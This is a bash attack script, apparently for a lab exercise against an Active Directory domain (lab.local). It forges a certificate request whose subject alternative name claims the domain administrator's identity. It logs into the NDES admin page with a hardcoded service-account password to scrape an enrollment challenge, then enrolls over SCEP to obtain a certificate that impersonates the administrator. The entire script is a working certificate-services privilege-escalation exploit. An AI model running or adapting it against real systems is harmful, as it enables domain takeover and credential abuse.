#!/usr/bin/env bash
# h16-scep.sh - build a spoofed CSR, get a fresh NDES challenge as svc-ndes,
# enroll over SCEP, and print the issued certificate.
set -uo pipefail
cd "$HOME/w3b11/h16/scep" || exit 1
S=/tmp/sscep-build/sscep
NDES='http://10.0.0.12/certsrv/mscep/mscep.dll'

cat > req.cnf <<'EOF'
[req]
distinguished_name=dn
req_extensions=ext
prompt=no
[dn]
CN=administrator
[ext]
subjectAltName=otherName:1.3.6.1.4.1.311.20.2.3;UTF8:administrator@lab.local
EOF

[ -f key.pem ] || openssl genrsa -out key.pem 2048
openssl req -new -key key.pem -config req.cnf -out req.csr
echo '--- CSR ---'
openssl req -in req.csr -noout -subject
openssl req -in req.csr -noout -text | grep -A2 'Subject Alternative Name'

echo '--- fresh challenge as LAB\svc-ndes ---'
curl -s --ntlm -u 'LAB\svc-ndes:P@ssw0rd-svc' 'http://10.0.0.12/certsrv/mscep_admin/' -o admin.html -w 'admin_http=%{http_code}\n'
CH=$(python3 - <<'PY'
import re, html
raw = open('admin.html', 'rb').read()
for enc in ('utf-16', 'utf-16-le', 'utf-8'):
    try:
        s = raw.decode(enc)
    except Exception:
        continue
    t = re.sub('<[^>]+>', ' ', s)
    t = html.unescape(t)
    m = re.search(r'challenge password is:\s*([0-9A-Fa-f]{8,})', t)
    if m:
        print(m.group(1))
        break
PY
)
echo "challenge=$CH"
[ -n "$CH" ] || { echo 'no challenge'; exit 2; }

echo '--- sscep enroll ---'
printf '%s\n' "$CH" | "$S" enroll -u "$NDES" -c ca.pem -k key.pem -r req.csr -l cert.pem -E aes256 -S sha256 2>&1 | tail -12

echo '--- issued certificate ---'
openssl x509 -in cert.pem -noout -subject -issuer -serial -dates -ext subjectAltName 2>&1
